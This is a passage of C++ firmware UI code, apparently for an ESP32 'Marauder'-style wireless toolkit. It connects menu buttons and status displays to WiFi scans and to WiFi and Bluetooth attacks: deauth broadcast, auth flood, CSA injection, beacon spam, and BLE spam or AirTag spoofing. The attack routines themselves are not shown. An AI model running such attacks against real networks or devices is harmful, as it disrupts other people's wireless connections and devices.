// WiFi results: live render each tick (mirrors finish_ble_scan pattern)
// ---------------------------------------------------------------------------
void render_wifi_results() {
    // Never destroy list children while the indev is tracking an object
    // inside the list — that would leave LVGL's indev state pointing at a
    // deleted object, causing all subsequent gestures to be ignored.
    if (results_list_is_active()) {
        return;
    }
    clear_results();
    char line[128] = {};

    switch (app.wifi_mode) {
        case WiFiMode::ap_scan: {
            add_result_header("Access Points");
            int n = access_points ? access_points->size() : 0;
            if (n == 0) {
                add_result_row("Scanning...");
            } else {
                int show = n > 20 ? 20 : n;
                for (int i = 0; i < show; ++i) {
                    const AccessPoint &ap_entry = access_points->get(i);
                    snprintf(line, sizeof(line), "%2d  ch%02d  %4ddBm  %s",
                             i + 1, ap_entry.channel, ap_entry.rssi,
                             ap_entry.essid.c_str());
                    add_result_row(line);
                }
            }
            snprintf(line, sizeof(line), "AP Scan: %d APs", n);
            set_status(line);
            break;
        }
        case WiFiMode::station: {
            add_result_header("Stations");
            // stations are only added when a data frame from a known AP is seen;
            // show APs count too so user knows the scan is working.
            int nap = access_points ? access_points->size() : 0;
            int n = stations ? stations->size() : 0;
            snprintf(line, sizeof(line), "APs seen: %d", nap);
            add_result_row(line);
            if (n == 0) {
                add_result_row("Waiting for station data frames...");
            } else {
                int show = n > 18 ? 18 : n;
                for (int i = 0; i < show; ++i) {
                    const Station &sta = stations->get(i);
                    snprintf(line, sizeof(line),
                             "%2d  %02X:%02X:%02X:%02X:%02X:%02X  %u pkts",
                             i + 1,
                             sta.mac[0], sta.mac[1], sta.mac[2],
                             sta.mac[3], sta.mac[4], sta.mac[5],
                             (unsigned)sta.packets);
                    add_result_row(line);
                }
            }
            snprintf(line, sizeof(line), "Station: %d clients  %d APs", n, nap);
            set_status(line);
            break;
        }
        case WiFiMode::probe_sniff: {
            add_result_header("Probe Requests");
            int n = probe_req_ssids ? probe_req_ssids->size() : 0;
            if (n == 0) {
                add_result_row("Listening...");
            } else {
                int show = n > 20 ? 20 : n;
                for (int i = 0; i < show; ++i) {
                    const ProbeReqSsid &pr = probe_req_ssids->get(i);
                    snprintf(line, sizeof(line), "%3dx  %s",
                             (int)pr.requests, pr.essid.c_str());
                    add_result_row(line);
                }
            }
            snprintf(line, sizeof(line), "Probe: %d SSIDs  mgmt=%lu",
                     n, (unsigned long)wifi_scan_obj.mgmt_frames);
            set_status(line);
            break;
        }
        case WiFiMode::deauth_sniff: {
            add_result_header("Deauth Sniff");
            snprintf(line, sizeof(line), "Deauth frames:  %lu",
                     (unsigned long)wifi_scan_obj.deauth_frames);
            add_result_row(line);
            snprintf(line, sizeof(line), "EAPOL frames:   %lu",
                     (unsigned long)wifi_scan_obj.eapol_frames);
            add_result_row(line);
            snprintf(line, sizeof(line), "Mgmt total:     %lu",
                     (unsigned long)wifi_scan_obj.mgmt_frames);
            add_result_row(line);
            snprintf(line, sizeof(line), "Data total:     %lu",
                     (unsigned long)wifi_scan_obj.data_frames);
            add_result_row(line);
            snprintf(line, sizeof(line), "Deauth Sniff: %lu frames",
                     (unsigned long)wifi_scan_obj.deauth_frames);
            set_status(line);
            break;
        }
        case WiFiMode::chan_analyzer: {
            add_result_header("Channel Activity (ch / frames)");
            // Find max value for normalising the bar
            uint8_t max_val = 1;
            for (int ch = 1; ch <= 13; ++ch) {
                if (wifi_scan_obj.channel_activity[ch - 1] > max_val)
                    max_val = wifi_scan_obj.channel_activity[ch - 1];
            }
            // Build sorted indices (simple insertion sort, 13 elements)
            int order[13]; for (int i = 0; i < 13; ++i) order[i] = i;
            for (int i = 1; i < 13; ++i) {
                int key = order[i];
                int j = i - 1;
                while (j >= 0 && wifi_scan_obj.channel_activity[order[j]] < wifi_scan_obj.channel_activity[key]) {
                    order[j + 1] = order[j]; --j;
                }
                order[j + 1] = key;
            }
            for (int r = 0; r < 13; ++r) {
                int ch = order[r] + 1;
                uint8_t cnt = wifi_scan_obj.channel_activity[ch - 1];
                // 8-char bar using block characters
                int bar_len = max_val > 0 ? (int)((cnt * 8) / max_val) : 0;
                char bar[9]; memset(bar, '#', bar_len); bar[bar_len] = '\0';
                snprintf(line, sizeof(line), "ch%02d  %3u  %s", ch, (unsigned)cnt, bar);
                add_result_row(line);
            }
            snprintf(line, sizeof(line), "Chan Scan  cur:%d", wifi_scan_obj.set_channel);
            set_status(line);
            break;
        }
        case WiFiMode::beacon_spam: {
            add_result_header("Beacon Spam");
            snprintf(line, sizeof(line), "Beacons sent: %lu",
                     (unsigned long)wifi_scan_obj.beacon_frames);
            add_result_row(line);
            add_result_row("Spamming random SSIDs...");
            snprintf(line, sizeof(line), "Beacon Spam: %lu pkts",
                     (unsigned long)wifi_scan_obj.beacon_frames);
            set_status(line);
            break;
        }
        case WiFiMode::deauth_attack: {
            add_result_header("Deauth Attack");
            snprintf(line, sizeof(line), "Deauth pkts: %lu",
                     (unsigned long)wifi_scan_obj.deauth_frames);
            add_result_row(line);
            add_result_row("Broadcasting deauth to all...");
            snprintf(line, sizeof(line), "Deauth: %lu",
                     (unsigned long)wifi_scan_obj.deauth_frames);
            set_status(line);
            break;
        }
        case WiFiMode::auth_flood: {
            add_result_header("Auth Flood");
            snprintf(line, sizeof(line), "Mgmt pkts: %lu",
                     (unsigned long)wifi_scan_obj.mgmt_frames);
            add_result_row(line);
            add_result_row("Flooding auth frames...");
            set_status("Auth Flood running");
            break;
        }
        case WiFiMode::csa_attack: {
            add_result_header("CSA Attack");
            snprintf(line, sizeof(line), "Mgmt pkts: %lu",
                     (unsigned long)wifi_scan_obj.mgmt_frames);
            add_result_row(line);
            add_result_row("Injecting CSA frames...");
            set_status("CSA Attack running");
            break;
        }
    }
}

// Stops live updates but stays on the results view so the user can scroll.
void stop_wifi_scan_freeze() {
    if (app.wifi_scan_state != WiFiScanState::running) {
        return;
    }
    wifi_scan_obj.StopScan(wifi_mode_to_constant(app.wifi_mode));
    app.wifi_scan_state = WiFiScanState::idle;
    set_hidden(app.ui.wifi_stop_button, true);
    set_status("Scan stopped — scroll freely. Press Back to return.");
}

void stop_wifi_scan() {
    if (app.wifi_scan_state != WiFiScanState::running) {
        return;
    }
    wifi_scan_obj.StopScan(wifi_mode_to_constant(app.wifi_mode));
    app.wifi_scan_state = WiFiScanState::idle;
    set_hidden(app.ui.wifi_stop_button, true);
    if (app.active) {
        show_wifi_menu();
    }
}

void start_wifi_mode(WiFiMode mode) {
    if (app.ble_scan_state == BleScanState::running) {
        set_status("Stop BLE first");
        return;
    }
    if (marauder_time_sync_busy()) {
        set_status("WiFi busy: NTP sync in progress");
        return;
    }

    // One-time hardware init: allocates all linked lists, inits WiFi/BLE hw.
    if (!app.wifi_setup_done) {
        wifi_scan_obj.RunSetup();
        app.wifi_setup_done = true;
    }

    // Clear stale data from any previous scan mode so results start fresh.
    if (access_points)    access_points->clear();
    if (stations)         stations->clear();
    if (probe_req_ssids)  probe_req_ssids->clear();
    memset(wifi_scan_obj.channel_activity, 0, sizeof(wifi_scan_obj.channel_activity));
    wifi_scan_obj.mgmt_frames   = 0;
    wifi_scan_obj.data_frames   = 0;
    wifi_scan_obj.deauth_frames = 0;
    wifi_scan_obj.eapol_frames  = 0;
    wifi_scan_obj.beacon_frames = 0;

    if (mode == WiFiMode::csa_attack) {
        inject_csa_target_ap();
    }

    app.wifi_mode = mode;
    show_wifi_results();
    clear_results();
    add_result_header(wifi_mode_title(mode));
    add_result_row(wifi_mode_hint(mode));
    if (is_wifi_attack(mode)) {
        add_result_row("WARNING: active attack running");
    }
    app.wifi_scan_state = WiFiScanState::running;
    app.wifi_last_chan_hop_ms = millis();
    app.scan_start_ms = millis();
    wifi_scan_obj.StartScan(wifi_mode_to_constant(mode));
    set_status(wifi_mode_title(mode));
}

void start_ble_scan(BleScanMode mode) {
    if (app.wifi_scan_state == WiFiScanState::running) {
        set_status("WiFi scan already running");
        return;
    }

    if (app.ble_scan_state == BleScanState::running) {
        set_status("Bluetooth scan already running");
        return;
    }

    clear_results();
    add_result_header(ble_mode_title(mode));
    app.ble_mode = mode;
    show_bluetooth_results();
    clear_results();
    add_result_header(ble_mode_title(mode));
    add_result_row(ble_mode_hint(mode));
    add_result_row("Scanning...");
    reset_ble_entries();
    app.ble_last_render_ms = 0;

    ble_host_shutdown();

    NimBLEDevice::setScanFilterMode(CONFIG_BTDM_SCAN_DUPL_TYPE_DEVICE);
    NimBLEDevice::setScanDuplicateCacheSize(200);
    NimBLEDevice::init("");

    NimBLEScan *scan = NimBLEDevice::getScan();
    scan->setScanCallbacks(&bt_callbacks, false);
    scan->setActiveScan(true);
    scan->setInterval(100);
    scan->setWindow(99);
    scan->setMaxResults(0);

    if (!scan->start(0, false, false)) {
        set_status("Failed to start Bluetooth scan");
        stop_ble_scan();
        return;
    }

    app.ble_initialized = true;
    app.ble_scan_state = BleScanState::running;
    app.scan_start_ms = millis();
    set_status(ble_mode_title(mode));
}

void finish_wifi_scan() {
    if (app.wifi_scan_state != WiFiScanState::running) {
        return;
    }

    // For WIFI_SCAN_CHAN_ACT, main() has no channel-hop branch, so we drive it.
    // Hop every 500 ms to give each channel time to accumulate frames.
    if (app.wifi_mode == WiFiMode::chan_analyzer) {
        uint32_t now = millis();
        if (now - app.wifi_last_chan_hop_ms >= 500) {
            app.wifi_last_chan_hop_ms = now;
            // Advance to next 2.4 GHz channel (1-13) wrapping around.
            int next_ch = (wifi_scan_obj.set_channel % 13) + 1;
            wifi_scan_obj.set_channel = next_ch;
            wifi_scan_obj.changeChannel(next_ch);
        }
    } else {
        wifi_scan_obj.main(millis());
    }

    uint32_t now = millis();
    if (now - app.wifi_last_render_ms < app.kWifiRenderIntervalMs) {
        return;  // Too soon — don't rebuild the list yet.
    }

    // Skip rebuild while the user is scrolling/pressing the list or any
    // descendant.  render_wifi_results() has the same guard, but checking
    // here avoids the overhead of entering the function at all.
    if (results_list_is_active()) {
        return;
    }

    app.wifi_last_render_ms = now;
    render_wifi_results();
}

void finish_ble_scan() {
    if (app.ble_scan_state != BleScanState::running) {
        return;
    }

    uint32_t now = millis();
    if (now - app.ble_last_render_ms < app.kBleRenderIntervalMs) {
        return;
    }

    if (results_list_is_active()) {
        return;
    }

    app.ble_last_render_ms = now;

    clear_results();
    add_result_header(ble_mode_title(app.ble_mode));
    add_result_row(ble_mode_hint(app.ble_mode));

    if (app.ble_entry_count == 0) {
        add_result_row("No BLE devices found yet");
        char line[96] = {};
        snprintf(line, sizeof(line), "%s active: 0 devices", ble_mode_title(app.ble_mode));
        set_status(line);
        return;
    }

    char line[160] = {};
    for (size_t i = 0; i < app.ble_entry_count; ++i) {
        const BleScanEntry &entry = app.ble_entries[i];
        snprintf(line, sizeof(line), "%02u  %4d dBm  %s", static_cast<unsigned>(i + 1), entry.rssi, entry.name.c_str());
        add_result_row(line);
        snprintf(line, sizeof(line), "    %s", entry.mac.c_str());
        add_result_row(line);
    }

    snprintf(line, sizeof(line), "%s active: %u devices", ble_mode_title(app.ble_mode), static_cast<unsigned>(app.ble_entry_count));
    set_status(line);
}

// Freezes the BLE scan/attack but stays on the results view for scrolling.
void stop_ble_freeze() {
    if (app.ble_scan_state != BleScanState::running) {
        return;
    }
    if (is_ble_attack(app.ble_mode)) {
        ble_spam_teardown();
    } else {
        if (app.ble_initialized) {
            NimBLEScan *scan = NimBLEDevice::getScan();
            if (scan && scan->isScanning()) scan->stop();
            if (scan) scan->clearResults();
            NimBLEDevice::deinit();
            app.ble_initialized = false;
        }
    }
    app.ble_scan_state = BleScanState::idle;
    set_hidden(app.ui.ble_stop_button, true);
    set_status("Stopped \xe2\x80\x94 scroll freely. Press Back to return.");
    ble_host_restart();
}

void ble_stop_button_event(lv_event_t *event) {
    LV_UNUSED(event);
    stop_ble_freeze();
}

void wifi_stop_button_event(lv_event_t *event) {
    LV_UNUSED(event);
    stop_wifi_scan_freeze();
}

void back_button_event(lv_event_t *event) {
    LV_UNUSED(event);

    if (app.view == AppView::wifi_results) {
        // Stop scan if still running, then go back to the wifi menu.
        if (app.wifi_scan_state == WiFiScanState::running) {
            wifi_scan_obj.StopScan(wifi_mode_to_constant(app.wifi_mode));
            app.wifi_scan_state = WiFiScanState::idle;
        }
        set_hidden(app.ui.wifi_stop_button, true);
        show_wifi_menu();
        return;
    }

    if (app.wifi_scan_state == WiFiScanState::running) {
        stop_wifi_scan();
        return;
    }

    if (app.ble_scan_state == BleScanState::running) {
        if (is_ble_attack(app.ble_mode)) {
            stop_ble_attack();
        } else {
            stop_ble_scan();
        }
        return;
    }

    if (app.view == AppView::wifi_attacks) {
        show_wifi_menu();
        return;
    }

    if (app.view == AppView::wifi_menu) {
        show_main_menu();
        return;
    }

    if (app.view == AppView::bluetooth_results) {
        // Already stopped (via Stop button or timeout) — just navigate back
        set_hidden(app.ui.ble_stop_button, true);
        if (is_ble_attack(app.ble_mode)) {
            show_bluetooth_attacks();
        } else {
            show_bluetooth_menu();
        }
        return;
    }

    if (app.view == AppView::bluetooth_attacks) {
        show_bluetooth_menu();
        return;
    }

    if (app.view == AppView::bluetooth_menu) {
        show_main_menu();
        return;
    }

    force_stop_all_rf();
    app.active = false;
    if (app.prev_screen) {
        lv_scr_load(app.prev_screen);
    } else {
        loadScreen(SCREEN_ID_SETTINGS);
    }
}

void wifi_button_event(lv_event_t *event) {
    LV_UNUSED(event);
    show_wifi_menu();
}

void bluetooth_button_event(lv_event_t *event) {
    LV_UNUSED(event);
    show_bluetooth_menu();
}

void bt_all_button_event(lv_event_t *event) {
    LV_UNUSED(event);
    start_ble_scan(BleScanMode::all);
}

void bt_airtag_button_event(lv_event_t *event) {
    LV_UNUSED(event);
    start_ble_scan(BleScanMode::airtag);
}

void bt_flipper_button_event(lv_event_t *event) {
    LV_UNUSED(event);
    start_ble_scan(BleScanMode::flipper);
}

void bt_meta_button_event(lv_event_t *event) {
    LV_UNUSED(event);
    start_ble_scan(BleScanMode::meta);
}

void bt_skimmer_button_event(lv_event_t *event) {
    LV_UNUSED(event);
    start_ble_scan(BleScanMode::skimmer);
}

void bt_attacks_button_event(lv_event_t *event) {
    LV_UNUSED(event);
    show_bluetooth_attacks();
}

void bt_sour_apple_button_event(lv_event_t *event) {
    LV_UNUSED(event);
    start_ble_attack(BleScanMode::sour_apple);
}

void bt_apple_juice_button_event(lv_event_t *event) {
    LV_UNUSED(event);
    start_ble_attack(BleScanMode::apple_juice);
}

void bt_swiftpair_button_event(lv_event_t *event) {
    LV_UNUSED(event);
    start_ble_attack(BleScanMode::swiftpair);
}

void bt_samsung_button_event(lv_event_t *event) {
    LV_UNUSED(event);
    start_ble_attack(BleScanMode::samsung);
}

void bt_google_button_event(lv_event_t *event) {
    LV_UNUSED(event);
    start_ble_attack(BleScanMode::google);
}

void bt_flipper_spam_button_event(lv_event_t *event) {
    LV_UNUSED(event);
    start_ble_attack(BleScanMode::flipper_spam);
}

void bt_spam_all_button_event(lv_event_t *event) {
    LV_UNUSED(event);
    start_ble_attack(BleScanMode::spam_all);
}

void bt_airtag_spoof_button_event(lv_event_t *event) {
    LV_UNUSED(event);
    start_ble_attack(BleScanMode::airtag_spoof);
}

// WiFi scan buttons
void wifi_ap_scan_button_event(lv_event_t *event) {
    LV_UNUSED(event);
    start_wifi_mode(WiFiMode::ap_scan);
}

void wifi_station_button_event(lv_event_t *event) {
    LV_UNUSED(event);
    start_wifi_mode(WiFiMode::station);
}

void wifi_probe_button_event(lv_event_t *event) {
    LV_UNUSED(event);
    start_wifi_mode(WiFiMode::probe_sniff);
}

void wifi_deauth_sniff_button_event(lv_event_t *event) {
    LV_UNUSED(event);
    start_wifi_mode(WiFiMode::deauth_sniff);
}

void wifi_chan_analyzer_button_event(lv_event_t *event) {
    LV_UNUSED(event);
    start_wifi_mode(WiFiMode::chan_analyzer);
}

void wifi_scans_attacks_button_event(lv_event_t *event) {
    LV_UNUSED(event);
    show_wifi_attacks();
}

// WiFi attack buttons
void wifi_beacon_spam_button_event(lv_event_t *event) {
    LV_UNUSED(event);
    start_wifi_mode(WiFiMode::beacon_spam);
}

void wifi_deauth_attack_button_event(lv_event_t *event) {
    LV_UNUSED(event);
    start_wifi_mode(WiFiMode::deauth_attack);
}

void wifi_auth_flood_button_event(lv_event_t *event) {
    LV_UNUSED(event);
    start_wifi_mode(WiFiMode::auth_flood);
}

void wifi_csa_button_event(lv_event_t *event) {
    LV_UNUSED(event);
    start_wifi_mode(WiFiMode::csa_attack);
}

void ensure_initialized() {
    if (app.initialized) {
        return;
    }

    marauder_ui_create(&app.ui);
    lv_obj_add_event_cb(app.ui.back_button, back_button_event, LV_EVENT_CLICKED, nullptr);
    lv_obj_add_event_cb(app.ui.wifi_scan_button, wifi_button_event, LV_EVENT_CLICKED, nullptr);
    lv_obj_add_event_cb(app.ui.bluetooth_button, bluetooth_button_event, LV_EVENT_CLICKED, nullptr);
    lv_obj_add_event_cb(app.ui.bt_all_button, bt_all_button_event, LV_EVENT_CLICKED, nullptr);
    lv_obj_add_event_cb(app.ui.bt_airtag_button, bt_airtag_button_event, LV_EVENT_CLICKED, nullptr);
    lv_obj_add_event_cb(app.ui.bt_flipper_button, bt_flipper_button_event, LV_EVENT_CLICKED, nullptr);
    lv_obj_add_event_cb(app.ui.bt_meta_button, bt_meta_button_event, LV_EVENT_CLICKED, nullptr);
    lv_obj_add_event_cb(app.ui.bt_skimmer_button, bt_skimmer_button_event, LV_EVENT_CLICKED, nullptr);
    lv_obj_add_event_cb(app.ui.bt_attacks_button, bt_attacks_button_event, LV_EVENT_CLICKED, nullptr);
    lv_obj_add_event_cb(app.ui.bt_sour_apple_button, bt_sour_apple_button_event, LV_EVENT_CLICKED, nullptr);
    lv_obj_add_event_cb(app.ui.bt_apple_juice_button, bt_apple_juice_button_event, LV_EVENT_CLICKED, nullptr);
    lv_obj_add_event_cb(app.ui.bt_swiftpair_button, bt_swiftpair_button_event, LV_EVENT_CLICKED, nullptr);
    lv_obj_add_event_cb(app.ui.bt_samsung_button, bt_samsung_button_event, LV_EVENT_CLICKED, nullptr);
    lv_obj_add_event_cb(app.ui.bt_google_button, bt_google_button_event, LV_EVENT_CLICKED, nullptr);
    lv_obj_add_event_cb(app.ui.bt_flipper_spam_button, bt_flipper_spam_button_event, LV_EVENT_CLICKED, nullptr);
    lv_obj_add_event_cb(app.ui.bt_spam_all_button, bt_spam_all_button_event, LV_EVENT_CLICKED, nullptr);
    lv_obj_add_event_cb(app.ui.bt_airtag_spoof_button, bt_airtag_spoof_button_event, LV_EVENT_CLICKED, nullptr);
    // WiFi buttons
    lv_obj_add_event_cb(app.ui.wifi_ap_scan_button,       wifi_ap_scan_button_event,       LV_EVENT_CLICKED, nullptr);
    lv_obj_add_event_cb(app.ui.wifi_station_button,       wifi_station_button_event,       LV_EVENT_CLICKED, nullptr);
    lv_obj_add_event_cb(app.ui.wifi_probe_button,         wifi_probe_button_event,         LV_EVENT_CLICKED, nullptr);
    lv_obj_add_event_cb(app.ui.wifi_deauth_sniff_button,  wifi_deauth_sniff_button_event,  LV_EVENT_CLICKED, nullptr);
    lv_obj_add_event_cb(app.ui.wifi_chan_analyzer_button,  wifi_chan_analyzer_button_event,  LV_EVENT_CLICKED, nullptr);
    lv_obj_add_event_cb(app.ui.wifi_scans_attacks_button, wifi_scans_attacks_button_event, LV_EVENT_CLICKED, nullptr);
    lv_obj_add_event_cb(app.ui.wifi_stop_button,          wifi_stop_button_event,          LV_EVENT_CLICKED, nullptr);
    lv_obj_add_event_cb(app.ui.ble_stop_button,           ble_stop_button_event,           LV_EVENT_CLICKED, nullptr);
    lv_obj_add_event_cb(app.ui.wifi_beacon_spam_button,   wifi_beacon_spam_button_event,   LV_EVENT_CLICKED, nullptr);
    lv_obj_add_event_cb(app.ui.wifi_deauth_attack_button, wifi_deauth_attack_button_event, LV_EVENT_CLICKED, nullptr);
    lv_obj_add_event_cb(app.ui.wifi_auth_flood_button,    wifi_auth_flood_button_event,    LV_EVENT_CLICKED, nullptr);
    lv_obj_add_event_cb(app.ui.wifi_csa_button,           wifi_csa_button_event,           LV_EVENT_CLICKED, nullptr);
    app.initialized = true;
    show_main_menu();
}

void MarauderBtScanAllCallbacks::onResult(const NimBLEAdvertisedDevice *advertised_device) {
    if (!advertised_device) {
        return;
    }

    upsert_ble_entry(*advertised_device);

    Serial.print(advertised_device->getRSSI());
    Serial.print(' ');
    Serial.print("Device: ");
    if (advertised_device->getName().length()) {
        Serial.println(advertised_device->getName().c_str());
        return;
    }

    Serial.println(advertised_device->getAddress().toString().c_str());
}

void marauder_run_active_rf_tick() {
    // Auto-timeout watchdog: stop any running scan/attack after kAutoTimeoutMs
    uint32_t now = millis();
    if (app.wifi_scan_state == WiFiScanState::running &&
        (now - app.scan_start_ms >= app.kAutoTimeoutMs)) {
        stop_wifi_scan_freeze();
        set_status("Auto-stopped (5 min timeout)");
    }
    if (app.ble_scan_state == BleScanState::running &&
        (now - app.scan_start_ms >= app.kAutoTimeoutMs)) {
        stop_ble_freeze();
        set_status("Auto-stopped (5 min timeout)");
    }

    if (app.wifi_scan_state == WiFiScanState::running) {
        finish_wifi_scan();
    }

    if (app.ble_scan_state == BleScanState::running) {
        if (is_ble_attack(app.ble_mode)) {
            finish_ble_attack();
        } else {
            finish_ble_scan();
        }
    }
}

} // namespace

extern "C" void marauder_app_init() {
    ensure_initialized();
}

extern "C" void marauder_app_tick() {
    if (!app.active) {
        if (marauder_app_is_busy()) {
            marauder_run_active_rf_tick();
        }
        return;
    }

    marauder_run_active_rf_tick();
}

extern "C" void marauder_force_stop_all() {
    force_stop_all_rf();
}

extern "C" void marauder_app_open() {
    app.active = true;
    app.prev_screen = lv_scr_act();
    show_main_menu();
    lv_scr_load(app.ui.screen);
}

extern "C" bool marauder_app_is_active() {
    return app.active;
}

extern "C" bool marauder_app_is_busy() {
    return app.wifi_scan_state == WiFiScanState::running ||
           app.ble_scan_state == BleScanState::running;
}
